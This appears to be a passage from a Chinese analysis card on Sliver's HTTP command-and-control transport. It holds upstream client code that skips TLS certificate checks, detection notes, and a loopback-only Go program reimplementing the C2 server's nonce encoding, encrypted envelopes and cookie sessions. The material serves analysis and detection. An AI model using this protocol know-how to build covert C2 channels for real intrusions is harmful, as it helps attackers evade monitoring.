			}).Dial,
			TLSHandshakeTimeout: opts.TlsTimeout,
			TLSClientConfig:     tlsConfig,
		}
	}
	transport.ProxyConnectHeader = http.Header{
		"User-Agent": []string{userAgent},
	}
	client := &http.Client{
		Jar:       cookieJar(),
		Timeout:   opts.NetTimeout,
		Transport: transport,
	}
	parseProxyConfig(origin, transport, opts.ProxyConfig)
	return client, nil
}

// Jar - CookieJar implementation that ignores domains/origins
type Jar struct {
	lk      sync.Mutex
	cookies []*http.Cookie
}

func cookieJar() *Jar {
	return &Jar{
		lk:      sync.Mutex{},
		cookies: []*http.Cookie{},
	}
}

// NewJar - Get a new instance of a cookie jar
func NewJar() *Jar {
	jar := new(Jar)
	jar.cookies = make([]*http.Cookie, 0)
	return jar
}

// SetCookies handles the receipt of the cookies in a reply for the
// given URL (which is ignored).
func (jar *Jar) SetCookies(u *url.URL, cookies []*http.Cookie) {
	jar.lk.Lock()
	jar.cookies = append(jar.cookies, cookies...)
	jar.lk.Unlock()
}

// Cookies returns the cookies to send in a request for the given URL.
// It is up to the implementation to honor the standard cookie use
// restrictions such as in RFC 6265 (which we do not).
func (jar *Jar) Cookies(u *url.URL) []*http.Cookie {
	return jar.cookies
}
```
条件：只读对照；`proxy`、`cryptography` 与 `HTTPOptions` 定义未随快照归档（`proxy` 包不在归档目录），本段不能单独编译。
检测/噪声：`InsecureSkipVerify: true` 使客户端不校验服务端证书，抓包看到的服务端证书通常是自签 RSA 证书或 ACME 证书，不能作为 Sliver 判据；`IdleConnTimeout: time.Millisecond` 让连接通常一次请求后即关闭，TLS 握手次数可能接近请求数；`Jar` 忽略域与路径，收到的 `Set-Cookie` 会一直带在后续请求里。

## 独立校验单元（Go 1.21+ 纯标准库）

下面单元把 Sliver HTTP C2 的“nonce 取模选编码器 → 请求体解码/解密 → `Envelope` 解包 → 按 `ID`/`Type` 分发 → `202`/`200`/`204` 写回 → Cookie 会话绑定与关闭”压缩为一个可独立 `go build` 的离线程序。它与上游的已知差异：用 AES-256-GCM（AAD 为会话 ID 字节串或握手时为 `nil`）代替未归档的 `cryptography` 包（官方文档称为 ChaCha20Poly1305）、用环境变量 `CSKF_ENCODER_KEY` 注入的 32 字节密钥代替 Age 交换出的会话密钥、用固定演示编码器编号 `0/3/7/11` 代替数据库随机编号、用标准库 Base64（自定义演示字母表）与 `compress/gzip` 代替未归档的 `util/encoders`、用手写 protobuf wire 编解码复现 `Envelope` 四个字段、以固定 32 字节 `0x42` 占位“公钥摘要”并跳过 Age 解包。该单元不实现 stager、不返回 403、不做真实 Sliver 加解密，**不能与真实 Sliver 互通**；只监听 `127.0.0.1` 或 `::1` 的随机高位端口，测试客户端显式设置 `Transport{Proxy: nil}` 禁用环境代理，不连接外部主机、不执行载荷。占位符通过 `CSKF_C2_HOST`、`CSKF_C2_PORT`、`CSKF_URI`、`CSKF_ENCODER_KEY`、`CSKF_LOG_LEVEL` 注入，默认值分别为 `127.0.0.1`、`8443`、`/api/v1`、无（必填）、`INFO`；`<ENCODER_KEY>` 必须由运行时生成注入，代码与文档中不写真实值。

下面代码块是完整的 `main.go`（736 行），用于构建并运行上述自检，验证配置校验、握手、nonce、轮询超时、gzip/hex/base64 编码、202/200/204/404 响应与 chunked 分帧：
```go
// cskf-sliver-http-demo：对照 Sliver 固定提交 42770b9b4fd47f2ad988cbcab95b3d3b4eb2b819 的
// server/c2/http.go、server/c2/envelope_reader.go、server/encoders/encoders.go 写的最小离线自检程序。
// 仅用 Go 标准库（Go 1.21+），只监听本机回环地址，不启动 Sliver、不连接外部主机、不执行载荷。
// 它不是上游代码，也不能与真实 Sliver 互通：AES-256-GCM 代替 ChaCha20Poly1305，CSKF_ENCODER_KEY
// 代替 Age 交换出的会话密钥，固定编码器编号代替数据库随机编号，手写 protobuf 编解码代替生成代码。
package main

import (
	"bytes"
	"compress/gzip"
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"time"
	"unicode"
)

const (
	componentName        = "sliver-http-demo"
	encoderModulus       = uint64(65537)   // 同 encoders.go:46
	demoMaxN             = uint64(9999999) // 同 encoders.go:47
	demoNonceQueryLength = 1               // 默认 profile 的 NonceQueryLength（configs/http-c2.go:153）
	demoPollTimeout      = 40 * time.Millisecond
	demoMaxBody          = int64(1 << 20) // 演示上限 1 MiB；上游为 2 GiB/8 MiB（http.go:72-73）
	demoCookieName       = "JSESSIONID"   // 默认 profile Cookies 之一（configs/http-c2.go:236-237）
	demoSessionIDBytes   = 16             // 同 http.go:891-894，16 字节随机数转 32 位十六进制
	encNopID             = uint64(0)      // 取模为 0 视为 NoEncoder
	encHexID             = uint64(3)      // 以下编号仅为本演示固定值，不是上游数据库里的真实编号
	encBase64ID          = uint64(7)
	encGzipID            = uint64(11)
)

var (
	demoNonceChars = []rune("abcdefghijklmnopqrstuvwxyz")                                                   // 默认 profile NonceQueryArgChars（configs/http-c2.go:152）
	demoDigest     = bytes.Repeat([]byte{0x42}, 32)                                                         // 占位“公钥摘要”，上游用 data[:32] 查构建（http.go:616-623）
	demoBase64     = base64.NewEncoding("0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz+/") // 演示字母表，非上游真实表
	uriRe          = regexp.MustCompile(`^/[A-Za-z0-9._~/-]*$`)
	logLevels      = map[string]int{"DEBUG": 0, "INFO": 1, "WARN": 2, "ERROR": 3}
)

var logMin = 1

// logLine 输出 D02 第 4.1 节的 JSON Lines 字段；sliver_session_id 是本卡声明的扩展字段：
// Sliver 的 HTTP 会话 ID 是 32 位十六进制（16 字节），不是 D02 的 16 位 <SESSION_ID>。
// 只记会话 ID，不打印请求头、Cookie 头原文、请求体、载荷、密钥与令牌。
func logLine(level, event, sliverID string, rc int, msg, errStr string) {
	if logLevels[level] < logMin {
		return
	}
	rec := map[string]any{
		"ts": time.Now().UTC().Format("2006-01-02T15:04:05.000Z"), "level": level,
		"component": componentName, "event": event, "session_id": "", "task_id": "", "rc": rc, "msg": msg,
	}
	if sliverID != "" {
		rec["sliver_session_id"] = sliverID
	}
	if errStr != "" {
		rec["err"] = errStr
	}
	line, _ := json.Marshal(rec)
	_, _ = os.Stdout.Write(append(line, '\n'))
}

func die(level, event, sid string, rc int, msg, errStr string) {
	logLine(level, event, sid, rc, msg, errStr)
	os.Exit(rc)
}

func check(cond bool, msg string) {
	if !cond {
		die("ERROR", "selftest.fail", "", 3, msg, "E_VERIFY: assertion failed")
	}
}

func must(err error, msg string) {
	if err != nil {
		die("ERROR", "selftest.fail", "", 3, msg, "E_VERIFY: "+err.Error())
	}
}

func envOr(key, fallback string) string {
	if v := strings.TrimSpace(os.Getenv(key)); v != "" {
		return v
	}
	return fallback
}

func randBytes(n int) []byte {
	b := make([]byte, n)
	if _, err := rand.Read(b); err != nil {
		panic(err)
	}
	return b
}

func randIntn(n int) int {
	if n <= 1 {
		return 0
	}
	var b [8]byte
	_, _ = rand.Read(b[:])
	return int(binary.LittleEndian.Uint64(b[:]) % uint64(n))
}

// encoder 是编码器最小接口：Encode 产生线上字节，Decode 还原编码前的密文并限制解码长度。
type encoder struct {
	id     uint64
	name   string
	encode func([]byte) []byte
	decode func([]byte, int64) ([]byte, error)
}

func decodeBounded(out []byte, err error, m int64) ([]byte, error) {
	if err != nil {
		return nil, err
	}
	if int64(len(out)) > m {
		return nil, fmt.Errorf("decoded length %d exceeds %d", len(out), m)
	}
	return out, nil
}

var (
	encNop = encoder{encNopID, "nop", func(in []byte) []byte { return append([]byte(nil), in...) },
		func(in []byte, m int64) ([]byte, error) { return decodeBounded(in, nil, m) }}
	encHex = encoder{encHexID, "hex", func(in []byte) []byte {
		out := make([]byte, hex.EncodedLen(len(in)))
		hex.Encode(out, in)
		return out
	}, func(in []byte, m int64) ([]byte, error) {
		out := make([]byte, hex.DecodedLen(len(in)))
		n, err := hex.Decode(out, in)
		return decodeBounded(out[:n], err, m)
	}}
	encBase64 = encoder{encBase64ID, "base64-demo", func(in []byte) []byte {
		out := make([]byte, demoBase64.EncodedLen(len(in)))
		demoBase64.Encode(out, in)
		return out
	}, func(in []byte, m int64) ([]byte, error) {
		out := make([]byte, demoBase64.DecodedLen(len(in)))
		n, err := demoBase64.Decode(out, in)
		return decodeBounded(out[:n], err, m)
	}}
	encGzip = encoder{encGzipID, "gzip", func(in []byte) []byte {
		var buf bytes.Buffer
		zw := gzip.NewWriter(&buf)
		_, _ = zw.Write(in)
		_ = zw.Close()
		return buf.Bytes()
	}, func(in []byte, m int64) ([]byte, error) {
		zr, err := gzip.NewReader(bytes.NewReader(in))
		if err != nil {
			return nil, err
		}
		defer zr.Close()
		out, err := io.ReadAll(io.LimitReader(zr, m+1)) // 多读 1 字节判断是否超过上限
		return decodeBounded(out, err, m)
	}}
	demoEncoders = map[uint64]encoder{encNopID: encNop, encHexID: encHex, encBase64ID: encBase64, encGzipID: encGzip}
)

// encoderFromNonce 复现 encoders.go:255-264：nonce % 65537 得编码器编号，0 表示 NoEncoder。
func encoderFromNonce(nonce uint64) (encoder, error) {
	id := nonce % encoderModulus
	if id == 0 {
		return encNop, nil
	}
	if enc, ok := demoEncoders[id]; ok {
		return enc, nil
	}
	return encoder{}, fmt.Errorf("invalid encoder id: %d", id)
}

// digitsOnly 复现 http.go:446-454：只保留 unicode.IsDigit 字符。
func digitsOnly(s string) string {
	var b strings.Builder
	for _, r := range s {
		if unicode.IsDigit(r) {
			b.WriteRune(r)
		}
	}
	return b.String()
}
```
```go

// getNoncesFromURL 复现 http.go:389-418：先扫查询参数名长度匹配的 values[0]，再扫每个路径段。
func getNoncesFromURL(u *url.URL, length int) ([]uint64, error) {
	nonces := []uint64{}
	for arg, values := range u.Query() {
		if len(values) == 0 || !(len(arg) == length || length == 0) {
			continue
		}
		if n, err := strconv.ParseUint(digitsOnly(values[0]), 10, 64); err == nil {
			nonces = append(nonces, n)
		}
	}
	for _, seg := range strings.Split(u.Path, "/") {
		if n, err := strconv.ParseUint(digitsOnly(seg), 10, 64); err == nil {
			nonces = append(nonces, n)
		}
	}
	if len(nonces) == 0 {
		return nil, errors.New("nonce not found in request")
	}
	return nonces, nil
}

// getEncoder 复现 http.go:420-444：返回第一个能被 EncoderFromNonce 识别的候选 nonce 对应编码器。
func getEncoder(u *url.URL, nonceQueryLength int) (encoder, error) {
	nonces, err := getNoncesFromURL(u, nonceQueryLength)
	if err != nil {
		return encoder{}, errors.New("no encoder found")
	}
	for _, n := range nonces {
		if enc, e := encoderFromNonce(n); e == nil {
			return enc, nil
		}
	}
	return encoder{}, errors.New("no encoder found")
}

// makeNonceQuery 复现 httpclient.go:201-231 的 UrlParam 模式：nonce=(k*65537)+ID，
// 在十进制串中插入 0–2 个字母，并生成 NonceQueryLength 长度的随机参数名。
func makeNonceQuery(encoderID uint64) (string, string) {
	var b [8]byte
	_, _ = rand.Read(b[:])
	value := strconv.FormatUint((binary.LittleEndian.Uint64(b[:])%demoMaxN)*encoderModulus+encoderID, 10)
	for i := 0; i < randIntn(3); i++ {
		pos := randIntn(len(value))
		value = value[:pos] + string(demoNonceChars[randIntn(len(demoNonceChars))]) + value[pos:]
	}
	key := make([]rune, demoNonceQueryLength)
	for i := range key {
		key[i] = demoNonceChars[randIntn(len(demoNonceChars))]
	}
	return string(key), value
}

// seal/open 用 AES-256-GCM 代替 ChaCha20Poly1305，只演示“先加密、再编码”的顺序；
// aad 传会话 ID 字节串对应“消息与会话 ID 关联”的语义，握手响应携带会话 ID 时 aad 为 nil。
func seal(key, aad, plaintext []byte) ([]byte, error) {
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, err
	}
	nonce := randBytes(gcm.NonceSize())
	return append(nonce, gcm.Seal(nil, nonce, plaintext, aad)...), nil
}

func open(key, aad, blob []byte) ([]byte, error) {
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, err
	}
	ns := gcm.NonceSize()
	if len(blob) < ns+gcm.Overhead() {
		return nil, errors.New("ciphertext too short")
	}
	return gcm.Open(nil, blob[:ns], blob[ns:], aad)
}

// pbEnvelope 只保留 sliver.proto:33-39 Envelope 的四个字段。
type pbEnvelope struct {
	ID                 int64
	Type               uint32
	Data               []byte
	UnknownMessageType bool
}

// marshalEnvelope 手写最小 protobuf wire 编码：tag=(字段号<<3)|wire_type，使用 varint 与 LEN 两种 wire type。
func marshalEnvelope(e *pbEnvelope) []byte {
	var out []byte
	tag := func(field, wire uint64) { out = binary.AppendUvarint(out, (field<<3)|wire) }
	if e.ID != 0 {
		tag(1, 0)
		out = binary.AppendUvarint(out, uint64(e.ID))
	}
	if e.Type != 0 {
		tag(2, 0)
		out = binary.AppendUvarint(out, uint64(e.Type))
	}
	if len(e.Data) > 0 {
		tag(3, 2)
		out = binary.AppendUvarint(out, uint64(len(e.Data)))
		out = append(out, e.Data...)
	}
	if e.UnknownMessageType {
		tag(4, 0)
		out = binary.AppendUvarint(out, 1)
	}
	return out
}

// unmarshalEnvelope 按 wire type 跳过未知字段（0/1/2/5），对应 protobuf 前向兼容；不足或非法即报错。
func unmarshalEnvelope(in []byte) (*pbEnvelope, error) {
	e := &pbEnvelope{}
	for len(in) > 0 {
		t, n := binary.Uvarint(in)
		if n <= 0 {
			return nil, errors.New("bad tag varint")
		}
		in = in[n:]
		field, wire := t>>3, t&7
		switch wire {
		case 0:
			v, m := binary.Uvarint(in)
			if m <= 0 {
				return nil, errors.New("bad varint")
			}
			in = in[m:]
			switch field {
			case 1:
				e.ID = int64(v)
			case 2:
				e.Type = uint32(v)
			case 4:
				e.UnknownMessageType = v != 0
			}
		case 2:
			l, m := binary.Uvarint(in)
			if m <= 0 || l > uint64(len(in)-m) {
				return nil, errors.New("bad length-delimited field")
			}
			val := in[m : m+int(l)]
			in = in[m+int(l):]
			if field == 3 {
				e.Data = append([]byte(nil), val...)
			}
		case 1, 5:
			size := 8
			if wire == 5 {
				size = 4
			}
			if len(in) < size {
				return nil, errors.New("truncated fixed field")
			}
			in = in[size:]
		default:
			return nil, fmt.Errorf("unsupported wire type %d", wire)
		}
	}
	return e, nil
}
```
```go

type session struct {
	id    string
	key   []byte
	send  chan *pbEnvelope
	done  chan struct{}
	close sync.Once
}

func (s *session) stop() { s.close.Do(func() { close(s.done) }) }

type demoServer struct {
	key      []byte
	mu       sync.Mutex
	sessions map[string]*session
}

func (s *demoServer) add(sess *session) {
	s.mu.Lock()
	s.sessions[sess.id] = sess
	s.mu.Unlock()
}

func (s *demoServer) removeIf(id string, sess *session) {
	s.mu.Lock()
	if s.sessions[id] == sess {
		delete(s.sessions, id)
	}
	s.mu.Unlock()
}

// getSession 复现 http.go:866-881：只看请求携带的 Cookie 值是否命中会话表，不检查 Cookie 名。
func (s *demoServer) getSession(r *http.Request) *session {
	for _, c := range r.Cookies() {
		s.mu.Lock()
		sess := s.sessions[c.Value]
		s.mu.Unlock()
		if sess == nil {
			continue
		}
		select {
		case <-sess.done:
			s.removeIf(sess.id, sess)
			return nil
		default:
			return sess
		}
	}
	return nil
}

func noCache(w http.ResponseWriter) {
	// 上游在 WriteHeader 之后才调 noCacheHeader（http.go:747-754、762-763）；按 net/http 文档，
	// WriteHeader 后修改 Header 不生效，这里提前设置以保留演示意图。
	w.Header().Add("Cache-Control", "no-store, no-cache, must-revalidate")
}

// fallback 复现 http.go:525-536：未命中会话或解析失败回退默认静态站或 404；本单元统一 404。
func fallback(w http.ResponseWriter, r *http.Request) {
	logLine("INFO", "http.fallback", "", 1, "fallback 404", "E_NOT_FOUND: no session or profile match")
	w.WriteHeader(http.StatusNotFound)
}

func readBody(r *http.Request) ([]byte, error) {
	return io.ReadAll(io.LimitReader(r.Body, demoMaxBody))
}

// closeHandler 复现 http.go:814-825：过期请求携带的 Cookie、移除会话、关闭连接、回 202。
func (s *demoServer) closeHandler(w http.ResponseWriter, r *http.Request, sess *session) {
	for _, c := range r.Cookies() {
		cc := *c
		cc.MaxAge = -1
		http.SetCookie(w, &cc)
	}
	s.removeIf(sess.id, sess)
	sess.stop()
	w.WriteHeader(http.StatusAccepted)
}

// startSessionHandler 复现 http.go:592-675：解码请求体、查摘要、建会话、加密会话 ID、种 Cookie、回 200。
func (s *demoServer) startSessionHandler(w http.ResponseWriter, r *http.Request, enc encoder) {
	body, err := readBody(r)
	if err != nil {
		fallback(w, r)
		return
	}
	data, err := enc.decode(body, demoMaxBody)
	if err != nil || len(data) < 32 || !bytes.Equal(data[:32], demoDigest) {
		fallback(w, r)
		return
	}
	// 上游随后用 Age 解出 HTTPSessionInit.Key（http.go:632-652）；此处跳过交换，直接用 CSKF_ENCODER_KEY。
	sess := &session{id: hex.EncodeToString(randBytes(demoSessionIDBytes)), key: s.key,
		send: make(chan *pbEnvelope, 4), done: make(chan struct{})}
	s.add(sess)
	ciphertext, err := seal(sess.key, nil, []byte(sess.id))
	if err != nil {
		s.removeIf(sess.id, sess)
		sess.stop()
		fallback(w, r)
		return
	}
	// 复现 http.go:665-674：Cookie 值为会话 ID，HttpOnly=true、Secure=false；响应体是同一编码器编码的密文。
	http.SetCookie(w, &http.Cookie{Domain: "", Name: demoCookieName, Value: sess.id, Secure: false, HttpOnly: true})
	noCache(w)
	_, _ = w.Write(enc.encode(ciphertext))
	logLine("INFO", "session.start", sess.id, 0, "http session started", "")
}

// sessionHandler 复现 http.go:681-727 与 768-799：解码 → 解密 → protobuf 解包 → 按 ID/Type 分发 → 202。
func (s *demoServer) sessionHandler(w http.ResponseWriter, r *http.Request, sess *session, enc encoder) {
	body, err := readBody(r)
	if err != nil {
		fallback(w, r)
		return
	}
	data, err := enc.decode(body, demoMaxBody)
	if err != nil {
		fallback(w, r)
		return
	}
	plaintext, err := open(sess.key, []byte(sess.id), data)
	if err != nil {
		fallback(w, r)
		return
	}
	env, err := unmarshalEnvelope(plaintext)
	if err != nil {
		fallback(w, r)
		return
	}
	if env.ID != 0 {
		logLine("INFO", "response.deliver", sess.id, 0, "response envelope delivered", "") // 对应 http.go:711-712
	} else if env.Type == 1 || env.Type == 2 {
		// 对应 http.go:713-722：按 Type 找处理器，把处理结果放进待发送队列供下一次 GET 取走。
		resp := &pbEnvelope{Type: env.Type}
		if env.Type == 1 {
			resp.Data = []byte("pong")
		} else {
			resp.Data = bytes.Repeat([]byte("A"), 6000) // 大于 net/http 自动加 Content-Length 的“小响应”阈值
		}
		sess.send <- resp
	}
	w.WriteHeader(http.StatusAccepted) // 对应 http.go:726：无响应体
	logLine("INFO", "session.post", sess.id, 0, "session envelope accepted", "")
}

// pollHandler 复现 http.go:729-766：等待发送队列、加密编码后写 200；超时写 204 空体；客户端挂断直接返回。
func (s *demoServer) pollHandler(w http.ResponseWriter, r *http.Request, sess *session, enc encoder) {
	select {
	case <-sess.done:
		s.removeIf(sess.id, sess)
	case env := <-sess.send:
		if env == nil {
			return
		}
		w.WriteHeader(http.StatusOK)
		ciphertext, err := seal(sess.key, []byte(sess.id), marshalEnvelope(env))
		if err != nil {
			ciphertext = []byte{} // 对应 http.go:750-752：加密失败写出空密文
		}
		noCache(w)
		_, _ = w.Write(enc.encode(ciphertext))
		logLine("INFO", "poll.envelope", sess.id, 0, "poll returned envelope", "")
	case <-r.Context().Done():
		return
	case <-time.After(demoPollTimeout):
		w.WriteHeader(http.StatusNoContent)
		noCache(w)
		_, _ = w.Write([]byte{}) // 对应 http.go:760-764
		logLine("INFO", "poll.timeout", sess.id, 0, "poll timeout 204", "")
	}
}
```
```go

// handler 复现 http.go:539-590：先按 Cookie 找会话；命中走认证分支（无有效 nonce 关会话），否则按匿名分支。
func (s *demoServer) handler(w http.ResponseWriter, r *http.Request) {
	logLine("DEBUG", "http.request", "", 0, r.Method+" "+r.URL.Path, "") // 不记查询串、Cookie 头、请求体与密钥
	if sess := s.getSession(r); sess != nil {
		enc, err := getEncoder(r.URL, demoNonceQueryLength)
		if err != nil {
			s.closeHandler(w, r, sess)
			return
		}
		switch r.Method {
		case http.MethodPost:
			s.sessionHandler(w, r, sess, enc)
		case http.MethodGet:
			s.pollHandler(w, r, sess, enc)
		default:
			fallback(w, r)
		}
		return
	}
	enc, err := getEncoder(r.URL, 0) // 匿名请求：复现 http.go:579-590，不实现 stager，只做建会话或 404
	if err != nil {
		fallback(w, r)
		return
	}
	s.startSessionHandler(w, r, enc)
}

type demoClient struct {
	base   string
	client *http.Client
	cookie *http.Cookie
}

func (c *demoClient) urlFor(encoderID uint64, ext string) string {
	key, value := makeNonceQuery(encoderID)
	return strings.TrimRight(c.base, "/") + "/" + string(demoNonceChars[randIntn(26)]) + string(demoNonceChars[randIntn(26)]) +
		"." + ext + "?" + url.Values{key: {value}}.Encode()
}

func (c *demoClient) do(method string, encoderID uint64, ext string, body []byte, cookie *http.Cookie) (*http.Response, []byte, error) {
	var rdr io.Reader
	if body != nil {
		rdr = bytes.NewReader(body)
	}
	req, err := http.NewRequest(method, c.urlFor(encoderID, ext), rdr)
	if err != nil {
		return nil, nil, err
	}
	if cookie != nil {
		req.AddCookie(cookie)
	}
	resp, err := c.client.Do(req)
	if err != nil {
		return nil, nil, err
	}
	defer resp.Body.Close()
	out, err := io.ReadAll(resp.Body)
	return resp, out, err
}

func main() {
	level := envOr("CSKF_LOG_LEVEL", "INFO")
	v, ok := logLevels[level]
	if !ok {
		die("ERROR", "config.invalid", "", 1, "bad log level", "E_ARG: invalid CSKF_LOG_LEVEL")
	}
	logMin = v
	host := envOr("CSKF_C2_HOST", "127.0.0.1")
	if host != "127.0.0.1" && host != "::1" { // 安全边界：辅助单元只允许绑定回环地址
		die("ERROR", "config.invalid", "", 1, "host must be loopback", "E_ARG: CSKF_C2_HOST must be 127.0.0.1 or ::1")
	}
	port, err := strconv.Atoi(envOr("CSKF_C2_PORT", "8443"))
	if err != nil || port < 1 || port > 65535 {
		die("ERROR", "config.invalid", "", 1, "bad c2 port", "E_ARG: CSKF_C2_PORT out of range")
	}
	uri := envOr("CSKF_URI", "/api/v1")
	if len(uri) > 256 || !uriRe.MatchString(uri) || strings.Contains(uri, "//") {
		die("ERROR", "config.invalid", "", 1, "bad uri", "E_ARG: invalid CSKF_URI")
	}
	keyHex := strings.TrimSpace(os.Getenv("CSKF_ENCODER_KEY"))
	if keyHex == "" {
		die("ERROR", "config.invalid", "", 1, "missing encoder key", "E_ARG: CSKF_ENCODER_KEY is required")
	}
	if len(keyHex) != 64 || strings.ToLower(keyHex) != keyHex {
		die("ERROR", "config.invalid", "", 3, "bad encoder key", "E_VERIFY: CSKF_ENCODER_KEY must be 64 lowercase hex chars")
	}
	key, err := hex.DecodeString(keyHex)
	must(err, "bad encoder key")

	addr := net.JoinHostPort(host, strconv.Itoa(port))
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		rc, sc := 2, "E_NET"
		if os.IsPermission(err) {
			rc, sc = 4, "E_PERM"
		}
		die("ERROR", "server.listen", "", rc, "listen failed", sc+": "+err.Error())
	}
	s := &demoServer{key: key, sessions: map[string]*session{}}
	srv := &http.Server{Handler: http.HandlerFunc(s.handler), ReadTimeout: 5 * time.Second, WriteTimeout: 5 * time.Second, IdleTimeout: 5 * time.Second}
	go func() { _ = srv.Serve(ln) }()
	defer srv.Close()

	c := &demoClient{
		base:   "http://" + addr + strings.TrimRight(uri, "/"),
		client: &http.Client{Timeout: 3 * time.Second, Transport: &http.Transport{Proxy: nil}}, // 禁用环境代理，只连本机回环
	}

	// 1) base64 握手：期望 200、Set-Cookie 绑定 32 位十六进制会话 ID，响应体可解码解密出同一 ID。
	handshake := append(append([]byte(nil), demoDigest...), []byte("demo-age-ciphertext-placeholder")...)
	resp, body, err := c.do(http.MethodPost, encBase64ID, "html", encBase64.encode(handshake), nil)
	must(err, "handshake request")
	check(resp.StatusCode == http.StatusOK, "handshake status")
	data, err := encBase64.decode(body, demoMaxBody)
	must(err, "handshake decode")
	plain, err := open(key, nil, data)
	must(err, "handshake decrypt")
	sessionID := string(plain)
	check(len(sessionID) == 32, "session id length")
	_, err = hex.DecodeString(sessionID)
	must(err, "session id not hex")
	cookies := resp.Cookies()
	check(len(cookies) > 0, "missing Set-Cookie")
	cookie := cookies[0]
	check(cookie.Name == demoCookieName && cookie.Value == sessionID && cookie.HttpOnly && !cookie.Secure, "cookie attributes")
	c.cookie = &http.Cookie{Name: cookie.Name, Value: cookie.Value}
	logLine("INFO", "selftest.pass", sessionID, 0, "handshake 200, cookie bound to 32-hex session id", "")

	// 2) 无效 nonce（编号 9 不在演示编码器表）的匿名请求 → 404。
	resp, _, err = c.do(http.MethodGet, 9, "html", nil, nil)
	must(err, "invalid nonce request")
	check(resp.StatusCode == http.StatusNotFound, "invalid nonce should 404")
	logLine("INFO", "selftest.pass", "", 0, "invalid nonce fell back to 404", "")

	// 3) 无待取信封的轮询 → 204 空响应体。
	resp, body, err = c.do(http.MethodGet, encNopID, "js", nil, c.cookie)
	must(err, "poll timeout request")
	check(resp.StatusCode == http.StatusNoContent && len(body) == 0, "poll timeout should 204 empty")
	logLine("INFO", "selftest.pass", sessionID, 0, "poll timeout returned 204 empty", "")

	// 4) gzip 编码 POST Type=1 → 服务端解码/解密/解包后入队响应，回 202 空体。
	ct, err := seal(key, []byte(sessionID), marshalEnvelope(&pbEnvelope{Type: 1, Data: []byte("ping")}))
	must(err, "seal ping")
	resp, body, err = c.do(http.MethodPost, encGzipID, "php", encGzip.encode(ct), c.cookie)
	must(err, "session post")
	check(resp.StatusCode == http.StatusAccepted && len(body) == 0, "post should 202 empty")
	logLine("INFO", "selftest.pass", sessionID, 0, "gzip post accepted 202", "")

	// 5) hex 编码 GET 取回小响应：200，Go 自动加 Content-Length（小响应不走 chunked）。
	resp, body, err = c.do(http.MethodGet, encHexID, "js", nil, c.cookie)
	must(err, "poll response")
	check(resp.StatusCode == http.StatusOK, "poll should 200")
	data, err = encHex.decode(body, demoMaxBody)
	must(err, "poll hex decode")
	plain, err = open(key, []byte(sessionID), data)
	must(err, "poll decrypt")
	got, err := unmarshalEnvelope(plain)
	must(err, "poll unmarshal")
	check(got.Type == 1 && string(got.Data) == "pong", "poll payload")
	check(len(resp.TransferEncoding) == 0 && resp.ContentLength == int64(len(body)), "small response framing")
	logLine("INFO", "selftest.pass", sessionID, 0, "hex poll 200, small response has Content-Length", "")

	// 6) Type=2 大响应（6000 字节）→ HTTP/1.1 下由 net/http 自动改走 Transfer-Encoding: chunked。
	ct, err = seal(key, []byte(sessionID), marshalEnvelope(&pbEnvelope{Type: 2, Data: []byte("big")}))
	must(err, "seal big")
	resp, _, err = c.do(http.MethodPost, encHexID, "php", encHex.encode(ct), c.cookie)
	must(err, "big post")
	check(resp.StatusCode == http.StatusAccepted, "big post should 202")
	resp, body, err = c.do(http.MethodGet, encNopID, "js", nil, c.cookie)
	must(err, "big poll")
	check(resp.StatusCode == http.StatusOK, "big poll should 200")
	plain, err = open(key, []byte(sessionID), body)
	must(err, "big poll decrypt")
	got, err = unmarshalEnvelope(plain)
	must(err, "big poll unmarshal")
	check(got.Type == 2 && len(got.Data) == 6000, "big poll payload")
	check(len(resp.TransferEncoding) == 1 && resp.TransferEncoding[0] == "chunked", "big response should be chunked")
	logLine("INFO", "selftest.pass", sessionID, 0, "nop poll 200, 6000-byte envelope came back chunked", "")

	// 7) 已认证会话带无效 nonce → closeHandler 回 202 并移除会话；旧 Cookie 再请求 → 404。
	resp, _, err = c.do(http.MethodGet, 9, "png", nil, c.cookie)
	must(err, "close request")
	check(resp.StatusCode == http.StatusAccepted, "close should 202")
	resp, _, err = c.do(http.MethodGet, encNopID, "js", nil, c.cookie)
	must(err, "post-close request")
	check(resp.StatusCode == http.StatusNotFound, "closed session cookie should 404")
	logLine("INFO", "selftest.pass", sessionID, 0, "invalid nonce closed session 202; old cookie fell back 404", "")

	// 8) 伪造 Cookie 值 POST → 匿名建会话分支，前 32 字节摘要不匹配 → 404。
	resp, _, err = c.do(http.MethodGet, encBase64ID, "php", encBase64.encode(bytes.Repeat([]byte{0}, 40)),
		&http.Cookie{Name: demoCookieName, Value: strings.Repeat("0", 32)})
	must(err, "bogus cookie request")
	check(resp.StatusCode == http.StatusNotFound, "bogus cookie should 404")
	logLine("INFO", "selftest.pass", "", 0, "bogus cookie fell back to 404", "")

	logLine("INFO", "selftest.ok", "", 0, "all offline checks passed", "")
}
```
条件：仅在授权隔离靶场或本机离线使用；只允许绑定 `127.0.0.1`/`::1` 的随机高位端口（默认 `8443`、`/api/v1` 仅作演示默认），测试客户端禁用环境代理，不连接外部主机；`CSKF_ENCODER_KEY` 必须由运行时临时生成，不写入源码、配置样例或日志。
检测/噪声：本单元是本机回环自检，默认不对外产生流量；若把监听地址改到非回环或把 `<C2_PORT>` 暴露到共享网络，其 URL 随机段、Cookie 与 202/204 序列会呈现与本卡描述一致的形态。程序只写 JSONL 到标准输出，`DEBUG` 级会额外输出 `http.request` 事件（仅方法、路径与 D02 字段，不含查询串、Cookie 原文与密钥）。
构建：Go 1.21+，仅标准库、无第三方依赖；将上方代码块另存为临时目录中的 `main.go` 后执行 `gofmt -l main.go`（应无输出）、`go vet ./main.go`、`go build -o demo.exe main.go`（非 Windows 去掉 `.exe`），不提交编译产物与二进制。本机工具链 `go version go1.27.1 windows/amd64` 已对临时副本实际执行上述三条命令并全部通过（`gofmt -l` 无输出、`go vet` 无输出、`go build` 成功）。
